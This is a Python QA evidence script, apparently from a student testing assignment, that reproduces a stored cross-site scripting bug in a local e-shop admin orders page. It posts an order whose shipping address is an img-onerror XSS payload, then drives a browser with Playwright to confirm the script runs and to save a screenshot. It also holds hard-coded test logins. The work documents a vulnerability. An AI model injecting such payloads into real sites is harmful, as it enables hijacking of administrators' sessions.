"""Manual-test evidence for FR18-EXT-01 (stored XSS in Web Admin > Đơn hàng). Run: python scripts/evidence_admin_xss.py"""
import json, socket, urllib.request, datetime
from playwright.sync_api import sync_playwright
API = "http://localhost:3000/api"
H = {"Content-Type": "application/json", "X-Student-Id": "23120317"}
def call(method, path, body=None, token=None):
    h = dict(H)
    if token: h["Authorization"] = "Bearer " + token
    r = urllib.request.Request(API + path, data=json.dumps(body).encode() if body is not None else None, headers=h, method=method)
    return json.loads(urllib.request.urlopen(r).read())
user = call("POST", "/login", {"email": "test@eshop.com", "password": "Test1234!"})["token"]
admin = call("POST", "/login", {"email": "admin@eshop.com", "password": "Admin123!"})["token"]
payload = "<img src=x onerror=\"document.title='XSS-23120317';this.insertAdjacentHTML('afterend','<b style=color:red>XSS EXECUTED - 23120317</b>')\">"
oid = call("POST", "/checkout", {"total_amount": 200000, "shipping_address": payload}, user)["orderId"]
print("order", oid)
with sync_playwright() as p:
    b = p.chromium.launch(channel="chrome")
    pg = b.new_page(viewport={"width": 1400, "height": 900})
    pg.goto("http://localhost:5174/")
    pg.evaluate("t => localStorage.setItem('adminToken', t)", admin)
    pg.reload(); pg.wait_for_timeout(800)
    pg.get_by_text("Đơn hàng", exact=False).first.click(); pg.wait_for_timeout(1200)
    title = pg.title(); print("document.title =", title)
    pg.evaluate("""s => { const d=document.createElement('div'); d.style.cssText='position:fixed;bottom:0;left:0;right:0;background:#111;color:#0f0;font:13px monospace;padding:6px;z-index:9999';
      d.textContent=s; document.body.appendChild(d); }""",
      f"FR18-EXT-01 | host={socket.gethostname()} | {datetime.datetime.now():%Y-%m-%d %H:%M:%S} | X-Student-Id=23120317 | order #{oid} | document.title after render = {title}")
    pg.screenshot(path="evidence/screenshots/BUG-FR18-05_admin_stored_xss.png", full_page=False)
    b.close()
